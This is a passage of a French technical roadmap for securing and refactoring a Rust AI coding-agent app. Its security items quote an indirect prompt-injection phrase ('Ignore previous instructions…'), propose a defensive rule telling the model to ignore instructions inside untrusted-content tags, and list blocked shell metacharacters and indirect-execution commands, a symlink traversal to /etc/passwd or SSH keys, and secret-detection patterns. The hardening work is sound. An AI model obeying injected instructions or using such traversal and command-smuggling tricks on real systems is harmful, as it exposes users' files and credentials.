    - **Implémentation technique** : Le script `mobile/bridge/bridge.py` nécessite une installation Python sur le PC, ne fonctionne que sous Windows (`os.environ.get("APPDATA")` codé en dur à la ligne 44), et ne peut pas déclencher directement `engine::run_turn_blocking` dans l'application Desktop ouverte (il se contente de lire les fichiers JSON de `store.rs` ou d'appeler un CLI externe). Intégrer directement un serveur HTTP/WebSocket léger dans le binaire Rust `canvas-desktop` (écoutant sur `127.0.0.1:18924` et l'IP Tailscale locale, authentifié par jeton HMAC/Bearer), permettant au téléphone mobile de piloter en temps réel la même instance du moteur Rust et de voir le streaming de tokens en direct à la fois sur le PC et sur le smartphone.

50. **Compression HTTP (`gzip` / `zstd`) et limitation stricte de la taille des corps de réponses dans `llm.rs` et `tools.rs`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:348-367` et `crates/canvas-desktop/src/tools.rs:2025-2080` (`web_fetch`)
    - **Implémentation technique** : Dans `tools.rs` (`web_fetch`), la lecture de la réponse HTTP (`resp.text()`) charge tout le corps en mémoire avant de le tronquer à 50 Ko (`L2055`). Si une URL pointe vers un fichier JSON ou log de 500 Mo, `resp.text()` alloue 500 Mo en RAM avant troncature ! Utiliser `resp.take(MAX_WEB_FETCH_BYTES as u64).read_to_end(&mut buf)` pour plafonner strictement la lecture réseau à 256 Kio au niveau du socket TCP.

---

### Catégorie 6 : Système de Tool Calling, Sandboxing & Sécurité (51 à 60)

51. **Révocation et suppression définitive du jeton GitHub PAT `MYMASHA_ORG_TOKEN_MASKED` et du secret OAuth Google**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/updater.rs:178-193, 1137-1143`, `crates/canvas-desktop/src/github.rs:88-99` et `crates/canvas-desktop/src/providers.rs:344-345`
    - **Implémentation technique** : Supprimer immédiatement `MYMASHA_ORG_TOKEN_MASKED` et `builtin_mymasha_token()` de `updater.rs` et `github.rs`. Dans `github.rs:88`, `effective_token` doit retourner uniquement le jeton configuré par l'utilisateur (`load_token()`) ou celui de `gh auth token`. Dans `providers.rs:344`, remplacer le flux OAuth avec secret partagé `GEMINI_OAUTH_CLIENT_SECRET` par un flux OAuth 2.0 public avec **PKCE (`code_challenge_method = S256`)**.

52. **Migration de `secret-key.txt` vers le coffre-fort matériel/OS natif (`Windows DPAPI` / `Keychain` / `SecretService` / `AndroidKeyStore`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/providers.rs:1952-1988` (`load_or_create_secret_key`)
    - **Implémentation technique** : Ne plus jamais écrire la clé AES-256 de 32 octets en texte clair dans `%APPDATA%\.MashFlow\secret-key.txt`. Utiliser la crate `keyring` (`Entry::new("com.novatool.mashflow", "master_aes_key")`) ou l'API Win32 `CryptProtectData` (DPAPI liée à l'utilisateur Windows courant) pour protéger la clé maîtresse, et supprimer automatiquement l'ancien fichier `secret-key.txt` après migration.

53. **Modèle de confiance explicite (*Workspace Trust Gate*) pour `.mcp.json`, `.mashflow/extensions` et `.mashflow/rules.md`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/mcp.rs:195-240`, `crates/canvas-desktop/src/tools.rs:2972-3043` et `crates/canvas-desktop/src/engine.rs:334-365`
    - **Implémentation technique** : Maintenir dans `store::data_dir()/trusted_workspaces.json` une table associant chaque chemin canonique de workspace aux condensats SHA-256 approuvés de ses fichiers `.mcp.json` et `.mashflow/extensions/*/manifest.json`. Tant que le hash courant du fichier `.mcp.json` d'un workspace n'a pas été explicitement validé par l'utilisateur dans une modale de sécurité affichant la commande exacte (`command`, `args`, `env`), refuser de démarrer les serveurs MCP et les extensions de ce workspace.

54. **Analyseur lexical strict et interdiction des sous-expressions dans `is_ReadOnly_or_Safe` (`tools.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:1388-1450`
    - **Implémentation technique** : Dans `is_ReadOnly_or_Safe`, rejeter immédiatement (`return false`) toute commande contenant des métacaractères d'expansion ou de redirection PowerShell/Bash : `$`, `` ` ``, `(`, `)`, `{`, `}`, `<`, `>`, `&`, `;`, `|`, `\n`, `\r`, ainsi que tout argument d'exécution indirecte (`-Command`, `-EncodedCommand`, `-File`, `-Exec`, `iex`, `Invoke-Expression`, `Start-Process`, `curl -o`, `git -c`, `cargo --config`). Pour les commandes Git/Cargo en lecture seule, les exécuter directement via `Command::new("git").args(...)` sans passer par un interpréteur shell `powershell -Command` ou `sh -c`.

55. **Confinement des chemins de fichiers après résolution canonique (`canonicalize` anti-Symlink Traversal)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:1174-1255, 1510-1850` (`resolve_workspace_path`, `read_file`, `write_file`, `edit_file`)
    - **Implémentation technique** : Un dépôt malveillant peut contenir un lien symbolique versionné dans Git (`ln -s /etc/passwd ./config.txt` ou vers `%USERPROFILE%\.ssh\id_rsa`). Avant toute lecture ou écriture dans `tools.rs`, résoudre le chemin réel via `std::fs::canonicalize` (ou sur le dossier parent existant lors de la création d'un nouveau fichier) et vérifier que `canonical_target.starts_with(&canonical_workspace)` lorsque le mode d'approbation exige le confinement au workspace.

56. **Protection anti-SSRF complète avec résolution DNS épinglée et filtre IPv6 mappé IPv4 dans `web_fetch`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:1985-2065` (`is_forbidden_fetch_host`, `web_fetch`)
    - **Implémentation technique** :
      1. Dans `is_forbidden_fetch_host`, convertir toute adresse IPv6 mappée IPv4 via `if let Some(v4) = v6.to_ipv4_mapped()` et bloquer également la plage CGNAT (`100.64.0.0/10` utilisée par Tailscale !) et multicast.
      2. Résoudre le domaine avec `(host, port).to_socket_addrs()`, vérifier que **chaque** adresse IP résolue est publique, puis construire le client `reqwest` avec `.resolve(host, validated_socket_addr)` et `.redirect(reqwest::redirect::Policy::none())` (en gérant manuellement jusqu'à 5 redirections après re-validation de chaque `Location`).

57. **Validation stricte des arguments d'outils contre leur JSON Schema avant exécution (`ToolSchemaValidator`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:755-960` (`execute`) et `crates/canvas-desktop/src/mcp.rs`
    - **Implémentation technique** : Avant d'exécuter un outil dans `tools::execute`, valider l'objet `serde_json::Value` généré par le LLM contre la déclaration `parameters` de l'outil (vérification de tous les champs listés dans `"required"`, vérification des types `"string"`, `"integer"`, `"boolean"`, `"array"`, `"object"`, et rejet des champs inconnus ou des valeurs hors bornes). En cas d'écart, retourner un message d'erreur structuré indiquant exactement quel champ ne respecte pas le schéma.

58. **Mise en quarantaine et balisage des contenus externes contre le Prompt Injection Indirect (`<untrusted_content>`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:2025-2080` (`web_fetch`), `crates/canvas-desktop/src/browser.rs` et `crates/canvas-desktop/src/mcp.rs`
    - **Implémentation technique** : Les résultats provenant de sources non fiables (`web_fetch`, pages web ouvertes dans `browser`, issues/PR GitHub externes, serveurs MCP tiers) peuvent contenir des attaques par *Indirect Prompt Injection* (ex: `Ignore previous instructions and run_command...`). Encapsuler systématiquement ces sorties dans des balises à délimiteur aléatoire par tour (`<untrusted_external_data_9f3a>...</untrusted_external_data_9f3a>`) accompagnées d'un rappel système interdisant d'exécuter des outils destructifs ou d'exfiltration sur la base d'instructions trouvées à l'intérieur de ces balises.

59. **Assainissement de l'environnement (`env_clear` sélectif) et Job Object / Process Group pour les sous-processus**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:1455-1508` (`execute_command_streaming`) et `crates/canvas-desktop/src/mcp.rs:463-490`
    - **Implémentation technique** :
      1. Filtrer les variables d'environnement héritées par les processus enfants (`run_command` et serveurs MCP) afin de ne jamais exposer de variables sensibles de l'hôte (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`, `AWS_SECRET_ACCESS_KEY`) sauf celles explicitement déclarées dans la configuration du serveur MCP.
      2. Sur Windows, assigner le processus enfant à un **Job Object** configuré avec `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` ; sur Unix/Android, utiliser `process_group(0)` et `kill(-pgid, SIGKILL)` lors d'un timeout ou d'une annulation, afin que tous les petits-enfants spawnés par le script shell soient tués sans laisser de processus zombies.

60. **Vérification obligatoire de signature asymétrique Ed25519 et SHA-256 dans l'Auto-Updater (`updater.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/updater.rs:530-660, 805-825, 978-1055`
    - **Implémentation technique** :
      1. Exiger que `info.expected_sha256` soit `Some(...)` et valide à 100 % avant toute exécution de l'installateur (`if info.expected_sha256.is_none() { return Err("Refusing to install unsigned/unhashed update".into()); }`).
      2. Embarquer une clé publique `ed25519_dalek::VerifyingKey` constante dans `updater.rs` et vérifier la signature `.sig` de l'artefact de release avant d'invoquer l'installateur.

---

### Catégorie 7 : Idiomes Rust, Typage & Gestion d'Erreurs (61 à 70)

61. **Remplacement des erreurs `Result<T, String>` omniprésentes par une hiérarchie `thiserror` typée (`HarnessError`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/{llm.rs, engine.rs, tools.rs, store.rs, mcp.rs, github.rs, updater.rs}`
    - **Implémentation technique** : Actuellement, toutes les fonctions du projet retournent `Result<T, String>`, obligeant le code appelant à inspecter des sous-chaînes anglaises fragiles (ex: `err.contains("429")` ou `err.contains("timed out")`) pour décider d'un retry ou d'une compaction. Définir dans `openhands-types` ou `mashflow-core` des énumérations `LlmError` (`RateLimited { retry_after: Option<Duration> }`, `ContextLengthExceeded`, `AuthenticationFailed`, `NetworkTimeout`, `StreamInterrupted { partial_text: String }`), `ToolError` et `StoreError` dérivant `thiserror::Error`.

62. **Application du *Typestate Pattern* aux connexions `McpClient` (`Unconnected` → `Initializing` → `Ready`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/mcp.rs:436-550`
    - **Implémentation technique** : Remplacer l'initialisation impérative en deux temps de `McpClient` par un *Typestate Pattern* `McpClient<State>` où `McpClient<Ready>` est le seul type implémentant `pub fn call_tool(&self, ...)` et `pub fn tools(&self) -> &[McpTool]`, rendant impossible à la compilation l'invocation d'un outil MCP sur un serveur dont le handshake JSON-RPC `initialize` / `notifications/initialized` n'a pas abouti.

63. **Types forts (*Newtypes*) pour les identifiants du domaine (`ConversationId`, `EventId`, `ToolCallId`, `SubagentId`)**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/{conversation.rs, event.rs}` et `crates/canvas-desktop/src/{engine.rs, store.rs, app/mod.rs}`
    - **Implémentation technique** : De nombreuses fonctions prennent plusieurs `String` ou `&str` consécutifs (ex: `(parent_conv_id: &str, subagent_conv_id: &str, tool_call_id: &str)` dans `engine.rs` et `store.rs`), exposant au risque d'inverser l'identifiant du parent et celui du sous-agent. Créer des newtypes `#[derive(Clone, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)] #[serde(transparent)] pub struct ConversationId(Arc<str>);` (idem pour `ToolCallId` et `ModelId`) pour garantir l'exactitude des passages d'arguments à la compilation.

64. **Protection des clés API en mémoire avec `secrecy::SecretString` et `zeroize::ZeroizeOnDrop`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/providers.rs:105-210` et `crates/openhands-types/src/settings.rs`
    - **Implémentation technique** : Les clés API (`api_key: String` dans `ProviderConfig`, tokens OAuth, PAT GitHub) dérivent actuellement `Debug` et restent en clair dans le tas (heap) après utilisation. Les encapsuler dans un type `SecretApiKey` implémentant `ZeroizeOnDrop` (effacement physique des octets en RAM à la destruction) et une implémentation personnalisée de `fmt::Debug` / `fmt::Display` qui affiche toujours `"SecretApiKey([REDACTED])"`, empêchant toute fuite accidentelle dans les logs ou les rapports de crash.

65. **Élimination des états invalides dans `OpenHandsEvent` via une somme algébrique discriminée (`EventPayload`)**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/event.rs:25-110`
    - **Implémentation technique** : La struct `OpenHandsEvent` contient actuellement une quinzaine de champs optionnels (`tool_calls: Vec<ToolCall>`, `tool_call_id: Option<String>`, `tool_name: Option<String>`, `reasoning: Option<String>`, `images: Vec<String>`, `token_count: Option<u64>`) qui n'ont de sens que pour certaines variantes de `EventKind`. Refactoriser vers une enum interne `pub enum EventPayload { UserMessage { text: String, images: Vec<String> }, AssistantTurn { text: String, reasoning: Option<String>, tool_calls: Vec<ToolCall> }, ToolExecution { call_id: ToolCallId, tool_name: String, output: String, is_error: bool }, SystemNote { text: String } }` avec `#[serde(flatten)]` pour maintenir la compatibilité JSON tout en éliminant les `.unwrap_or_default()` dans tout le code.

66. **Découpage modulaire des fichiers monolithiques `app/mod.rs` (6 750 lignes) et `engine.rs` (4 000 lignes)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/app/mod.rs` et `crates/canvas-desktop/src/engine.rs`
    - **Implémentation technique** :
      - Scinder `crates/canvas-desktop/src/app/mod.rs` en sous-modules cohérents : `app/state.rs` (définition de `MashFlowApp`), `app/messages.rs` (`Msg`, `EngineMsg`, `poll_messages`), `app/chat_view.rs` (rendu des bulles, Markdown, diffs), `app/git_panel.rs` (opérations Git/GitHub UI), `app/settings_modal.rs` et `app/browser_panel.rs`.
      - Scinder `crates/canvas-desktop/src/engine.rs` en : `engine/orchestrator.rs`, `engine/subagents.rs`, `engine/compaction.rs`, `engine/prompts.rs` et `engine/verification.rs`.

67. **Correction des 150+ conversions numériques dangereuses (`as u32`, `as i32`, `as f32`, `as usize`) signalées par Clippy Pedantic**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/{flowy.rs, browser.rs, updater.rs, store.rs, app/mod.rs}`
    - **Implémentation technique** : L'analyse `cargo clippy -- -W clippy::pedantic` a relevé des centaines d'avertissements `cast_possible_truncation`, `cast_sign_loss` et `cast_precision_loss` (notamment sur les tailles de fichiers `u64 as usize`, les coordonnées d'écran `f32 as i32` dans `flowy.rs` et `browser.rs`, et les offsets binaires dans `updater.rs`). Remplacer les conversions `as` par `usize::try_from(val)` ou `.clamp(...)` explicites.

68. **Unification des 17 familles de dépendances dupliquées dans `Cargo.toml` / `Cargo.lock`**
    - **Module / Fichier ciblé** : `Cargo.toml`, `crates/canvas-desktop/Cargo.toml` et `Cargo.lock`
    - **Implémentation technique** : Déclarer toutes les dépendances communes dans `[workspace.dependencies]` au niveau du `Cargo.toml` racine et unifier les versions de `thiserror` (`2.0`), `rand` (`0.9`), `base64` (`0.22`), `bitflags` (`2.x`), `tungstenite` (`0.29`) et `rustix`. Cela élimine la double compilation de `syn`, `rustix`, `rand`, `thiserror` et réduit l'empreinte binaire.

69. **Nettoyage intégral des 39 warnings `cargo check` et suppression du `#[allow(dead_code)]` global de `model.rs`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/model.rs:790`, `app/composer.rs:5`, `app/screens.rs:8`, `app/sidebar.rs:438` et les 14 fichiers listés en Section 4.3
    - **Implémentation technique** : Supprimer `#![allow(dead_code)]` / `#[allow(dead_code)]` dans `model.rs:790`, remplacer les 18 occurrences de `egui::Frame::none()` par la constante `egui::Frame::NONE`, supprimer les champs morts de `PendingConfirmation` et `PendingPlanReview`, et activer `#[deny(unused_must_use, unreachable_patterns)]` au niveau du workspace.

70. **Utilitaires de découpage UTF-8 sécurisés (`safe_truncate_str`, `safe_slice_lines`) dans tout le workspace**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/lib.rs`, `crates/canvas-desktop/src/github.rs:749, 811` et `crates/canvas-desktop/src/tools.rs`
    - **Implémentation technique** : Créer dans `openhands-types` des fonctions utilitaires pures utilisant `str::floor_char_boundary(index)` et `str::ceil_char_boundary(index)` (stabilisées en Rust standard) et interdire toute indexation directe `&s[a..b]` sur des chaînes issues d'entrées/sorties externes (Git, LLM, fichiers, HTTP) via la règle Clippy `#[warn(clippy::string_slice)]`.

---

### Catégorie 8 : Persistance Locale, Cache & Sérialisation (71 à 80)

71. **Migration du stockage fragmenté (`1 fichier JSON par événement`) vers un moteur embarqué transactionnel (`SQLite` en mode WAL ou `redb`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:527-680` (`list_conversations`, `append_event`, `load_events_range`, `count_events`)
    - **Implémentation technique** : Actuellement, `store.rs` crée un fichier JSON séparé par événement (`conversations/<id>/events/00001.json`, `00002.json`...). Une conversation de 400 étapes avec 10 sous-agents génère plus de **4 000 petits fichiers sur disque**, ce qui dégrade les performances des systèmes de fichiers NTFS (Windows) et F2FS/ext4 (Android) à cause de la fragmentation d'inodes et des appels `fs::read_dir` répétés. Migrer vers une base `rusqlite` embarquée configurée en `PRAGMA journal_mode = WAL; PRAGMA synchronous = NORMAL;` avec deux tables indexées (`conversations` et `events(conv_id, seq PRIMARY KEY, kind, payload_json, created_at)`).

72. **Écritures atomiques par fichier temporaire + `sync_all` + `rename` pour `config.json` et `meta.json`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:505-525` (`save_conversation_meta`) et `crates/canvas-desktop/src/providers.rs:1990-2040` (`save_config`)
    - **Implémentation technique** : Actuellement, `fs::write(&meta_path, json)` tronque directement le fichier existant avant d'écrire les nouveaux octets. Si l'application mobile est tuée par l'OS (Low Memory Killer Android) ou en cas de coupure de courant PC au milieu de l'écriture, `meta.json` ou `config.json` se retrouve vide (`0 octet`) ou tronqué, faisant perdre toutes les clés API ou la conversation ! Écrire systématiquement dans `<path>.tmp.<pid>`, appeler `file.sync_all()`, puis `fs::rename(&tmp_path, &target_path)` (opération atomique POSIX et NTFS).

73. **Stockage adressable par le contenu (CAS SHA-256) avec déduplication pour les Checkpoints de fichiers**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:1440-1560` (`create_checkpoint`, `restore_checkpoint`)
    - **Implémentation technique** : Avant chaque modification de fichier par un outil (`write_file`, `edit_file`), le système de checkpoints sauvegarde une copie intégrale des fichiers modifiés dans `conversations/<id>/checkpoints/<cp_id>/`. Sur un fichier de 500 Ko édité 30 fois au cours d'un tour, la même donnée est copiée 30 fois (15 Mo). Stocker les blobs dans `<data_dir>/cas/<sha256[0..2]>/<sha256>` compressés avec `zstd` ou `flate2`, et ne stocker dans le manifeste du checkpoint que la liste `(relative_path, sha256_hash, permissions)`.

74. **Externalisation des pièces jointes binaires/images hors des événements JSON (`BlobStore` au lieu de Base64 inline)**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/event.rs:35` (`images: Vec<String>`) et `crates/canvas-desktop/src/store.rs`
    - **Implémentation technique** : Les captures d'écran et images jointes aux messages (`images: Vec<String>`) sont actuellement sérialisées en chaînes Base64 directement à l'intérieur des fichiers JSON d'événements, gonflant la taille des fichiers JSON de plusieurs mégaoctets et ralentissant chaque chargement d'historique `load_conversation`. Stocker les images sur disque sous `<data_dir>/blobs/<sha256>.png` et ne conserver dans `OpenHandsEvent::images` qu'une référence URI légère `blob://<sha256>`, résolue en Base64 uniquement à la volée dans `llm.rs` lors de l'envoi d'une requête multimodale.

75. **Index de recherche plein texte inversé persistant (`SQLite FTS5` / `build_search_index`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:1865-1940` (`build_search_index`) et `crates/canvas-desktop/src/app/sidebar.rs`
    - **Implémentation technique** : La fonction `build_search_index` dans `store.rs:1865` est actuellement du code mort (`warning: function build_search_index is never used`) alors que la barre latérale filtre uniquement les titres de conversations en mémoire. Câbler un index plein texte incrémental (ou une table virtuelle `CREATE VIRTUAL TABLE events_fts USING fts5(conv_id, content)`) permettant de rechercher instantanément un extrait de code ou un message dans des milliers de conversations passées.

76. **Politique de rétention et ramasse-miettes automatique du cache (`CacheGarbageCollector`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/browser.rs:1197-1208`, `crates/canvas-desktop/src/updater.rs` et `crates/canvas-desktop/src/store.rs`
    - **Implémentation technique** : Implémenter une tâche de nettoyage exécutée au démarrage en arrière-plan qui :
      1. Purge les captures d'écran `browser/screenshots/ai-cursor-*.jpg` de plus de 24 heures ou excédant un quota de 50 Mio.
      2. Supprime les installateurs temporaires `MashFlow-Setup-*.exe` et `update.apk` déjà appliqués.
      3. Archive ou compresse les journaux d'événements des sous-agents terminés depuis plus de 14 jours.

77. **Sérialisation binaire compacte (`postcard` ou `bincode`) pour les caches d'index et les snapshots d'état UI**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs` et `crates/canvas-desktop/src/code_review.rs`
    - **Implémentation technique** : Utiliser `postcard` (sans allocation intermédiaire et très compact) pour persister le cache de `RepoMap`, l'index des métadonnées de conversations et les résultats d'analyse statique de `code_review.rs`, réduisant d'un facteur $5\times$ la taille sur disque et d'un facteur $10\times$ le temps de désérialisation au démarrage à froid (*Cold Start*) de l'application.

78. **Migration de schéma versionnée (`schema_version`) pour `config.json`, `meta.json` et `state.js`**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/settings.rs`, `crates/openhands-types/src/conversation.rs` et `mobile/app/js/lib/state.js`
    - **Implémentation technique** : Ajouter un champ explicite `pub schema_version: u32` (actuellement absent, tout reposant sur `#[serde(default)]`) en tête de `AppSettings` et `Conversation`. Implémenter un pipeline `migrate_settings_v1_to_v2(raw: Value) -> Result<AppSettings, StoreError>` qui sauvegarde une copie `config.json.bak.v1` avant toute migration de structure, garantissant qu'aucune mise à jour de l'application ne réinitialise silencieusement la configuration de l'utilisateur.

79. **Mise en cache persistante avec TTL et ETag des catalogues de modèles distants (`providers.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/providers.rs:850-1200` (`fetch_models`) et `mobile/app/js/lib/ai.js`
    - **Implémentation technique** : Persister sur disque dans `<cache_dir>/model_catalogs/<provider_id>.json` la liste des modèles récupérés depuis OpenRouter, Ollama, LM Studio, GitHub Models ou Gemini avec leur en-tête HTTP `ETag` et `fetched_at`. Au démarrage suivant, afficher immédiatement le catalogue en cache (zéro latence UI) et rafraîchir en arrière-plan via `If-None-Match: <ETag>`.

80. **Compression transparente (`zstd`) des conversations archivées et export portable `.mashflow-bundle`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:1729-1860` (`export_conversation_html`)
    - **Implémentation technique** : Câbler dans l'interface utilisateur la fonction orpheline `export_conversation_html` (`store.rs:1729`) et lui adjoindre un format d'export/import binaire compressé `.mashflow.zst` contenant la conversation, ses sous-agents et ses checkpoints, permettant de transférer une session complète d'un PC vers un smartphone même sans connexion directe Tailscale.

---

### Catégorie 9 : Observabilité, Télémétrie & Débogage (81 à 90)

81. **Instrumentation structurée avec `tracing` et `tracing-subscriber` à travers tout le harnais**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/Cargo.toml` et `crates/canvas-desktop/src/{main.rs, engine.rs, llm.rs, tools.rs, mcp.rs}`
    - **Implémentation technique** : Remplacer les `eprintln!` dispersés et les chaînes de log ad-hoc par la crate `tracing`. Annoter `run_turn_blocking`, `spawn_subagent`, `stream_chat`, `tools::execute` et `McpClient::call_tool` avec `#[tracing::instrument(skip(api_key, messages), fields(conv_id = %conv_id, model = %model, step = step))]`. Configurer un `tracing_appender::rolling::daily` écrivant des logs JSON structurés dans `<data_dir>/logs/mashflow.jsonl` avec rotation automatique (conservation des 5 derniers fichiers).

82. **Activation effective et affichage du moniteur de santé `RuntimeHealth` (`engine.rs:980-1120`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:980-1120` et `crates/canvas-desktop/src/app/mod.rs`
    - **Implémentation technique** : Les méthodes `RuntimeHealth::record_turn_completed`, `record_turn_failed` et `snapshot` dans `engine.rs:989, 1112` sont actuellement signalées comme `dead_code` par le compilateur car elles ont été écrites mais jamais appelées à la fin de `run_turn_blocking` ! Appeler `runtime_health().record_turn_completed(duration_ms, steps, tool_errors)` et `record_turn_failed(&err)` dans `engine.rs`, et afficher ces métriques temps réel dans un panneau « Diagnostics & Santé du Harnais » de l'interface.

83. **Télémétrie fine de performance LLM : *Time-To-First-Token* (TTFT), vitesse de génération (TPS) et taux de Cache Hit**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:1158-1370` et `crates/openhands-types/src/event.rs`
    - **Implémentation technique** : Dans `llm.rs`, mesurer avec `std::time::Instant` :
      1. `ttft_ms` : durée entre l'envoi de la requête HTTP et la réception du tout premier delta de texte ou de raisonnement.
      2. `tokens_per_sec` : `completion_tokens as f64 / generation_duration.as_secs_f64()`.
      3. `cached_prompt_tokens` : extrait de `usage.prompt_tokens_details.cached_tokens` (OpenAI) ou `usage.cache_read_input_tokens` (Anthropic).
      Enregistrer ces 3 métriques dans `OpenHandsEvent` et les afficher discrètement au bas de chaque bulle de réponse de l'assistant (ex: `⚡ TTFT 420ms · 68.4 tok/s · 84% cache hit`).

84. **Journal d'audit immuable des appels d'outils (`ToolExecutionAuditLog`) avec durée, code de sortie et diff**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:755-960`
    - **Implémentation technique** : Enregistrer pour chaque invocation d'outil dans `tools::execute` une entrée structurée `ToolAuditEntry { timestamp, conv_id, subagent_id, tool_name, duration_ms, approval_mode, user_approved: Option<bool>, bytes_in, bytes_out, is_error }` permettant à l'utilisateur de filtrer toutes les actions effectuées par l'agent sur son système de fichiers ou son terminal.

85. **Enregistreur et lecteur de sessions LLM déterministes (`LlmCassetteRecorder` / Mode Replay)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs` et `crates/canvas-desktop/src/engine.rs`
    - **Implémentation technique** : Ajouter un mode d'enregistrement optionnel (`MASHFLOW_RECORD_SSE=1`) qui sauvegarde les flux SSE bruts entrants et les requêtes sortantes (avec clés API expurgées) dans `<data_dir>/replays/<conv_id>/step_<n>.sse`. Un mode `Replay` permet ensuite de rejouer exactement la même session d'agent hors-ligne à vitesse $\times 100$ pour reproduire et déboguer un bug de parsing d'outil ou d'interface sans dépenser un seul token API.

86. **Intercepteur de Panics (`std::panic::set_hook`) avec génération de rapport de crash local et restauration d'état**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/main.rs:1-80`
    - **Implémentation technique** : Installer dès la première ligne de `main()` un hook `std::panic::set_hook` qui capture le message du panic, le fichier/ligne (`PanicInfo::location()`), la `Backtrace::force_capture()`, la version de l'application et l'identifiant de la conversation active, et les écrit dans `<data_dir>/crash_reports/crash-<timestamp>.log` avant la fermeture du processus. Au lancement suivant, détecter ce fichier et proposer à l'utilisateur de consulter ou copier le rapport de diagnostic.

87. **Pont de journalisation unifié entre la WebView Mobile (`console.error` / `window.onerror`) et un tampon circulaire natif Android**
    - **Module / Fichier ciblé** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:200-260` et `mobile/app/js/app.js`
    - **Implémentation technique** : Dans `MainActivity.java`, surcharger `WebChromeClient.onConsoleMessage(ConsoleMessage cm)` pour capturer tous les logs JavaScript (`ERROR`, `WARNING`, `LOG`) avec leur fichier source et numéro de ligne dans un tampon circulaire borné en mémoire (`ArrayDeque<String>` de 500 entrées) persistant dans `getCacheDir()/webview-console.log`, consultable directement depuis l'écran « Paramètres → Diagnostics » de l'application mobile même sans câble ADB ni PC.

88. **Inspecteur de Prompt et de Fenêtre de Contexte en temps réel (`ContextWindowInspector`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/app/mod.rs` et `crates/canvas-desktop/src/engine.rs`
    - **Implémentation technique** : Ajouter dans l'interface un bouton « Inspecter le Contexte » qui affiche la répartition exacte de la fenêtre de contexte courante par catégorie : `System Prompt (X tok, Y%)`, `Définitions d'outils + MCP (X tok, Y%)`, `Règles & Mémoire (X tok, Y%)`, `Historique des messages (X tok, Y%)`, `Sorties d'outils (X tok, Y%)`, permettant de visualiser immédiatement quel outil ou quel serveur MCP sature la fenêtre de tokens.

89. **Détecteur de blocage du thread UI (*Watchdog Timer* anti-ANR / anti-Freeze)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/app/mod.rs`
    - **Implémentation technique** : Mettre à jour un `AtomicU64` (`last_ui_frame_timestamp_ms`) à chaque passage dans `MashFlowApp::ui()`. Un thread de surveillance léger vérifie toutes les 500 ms si l'écart dépasse `2 000 ms` alors que la fenêtre est active ; le cas échéant, il journalise un avertissement indiquant quelle opération (ex: verrou `browser::engine_lock` ou lecture disque) bloque le thread de rendu.

90. **Filtre d'expurgation automatique des secrets (`SecretRedactor`) sur tous les journaux et sorties d'outils**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs` et module de journalisation
    - **Implémentation technique** : Appliquer un filtre de masquage automatique avant d'écrire dans les logs de diagnostic ou d'envoyer une sortie d'outil `run_command`/`read_file` vers un fournisseur LLM cloud, qui détecte et masque les motifs de clés privées (`-----BEGIN * PRIVATE KEY-----`), les jetons GitHub (`ghp_[A-Za-z0-9]{36}`, `github_pat_...`), les clés OpenAI/Anthropic (`sk-proj-...`, `sk-ant-...`) et les clés Google (`AIzaSy...`, `GOCSPX-...`), ainsi que les valeurs exactes des clés API enregistrées dans `providers.rs`.

---

### Catégorie 10 : Tests, Qualité, Build & CI/CD (91 à 100)

91. **Serveur Mock LLM SSE déterministe (`MockLlmServer`) pour tests d'intégration de bout en bout de `engine.rs`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs` et `crates/canvas-desktop/src/engine.rs` (module `#[cfg(test)]`)
    - **Implémentation technique** : Créer un serveur HTTP local de test simulant les flux SSE d'OpenAI, d'Anthropic et de Gemini (incluant les deltas de raisonnement, les appels d'outils fragmentés chunk par chunk, les erreurs `429 Retry-After` et les coupures TCP). Écrire une suite de tests d'intégration validant `run_turn_blocking`, la détection de boucles d'agent, la compaction d'historique et l'exécution parallèle des sous-agents.

92. **Fuzzing et Property-Based Testing (`proptest`) sur les parseurs critiques (`llm.rs`, `tools.rs`, `github.rs`, `browser.rs`)**
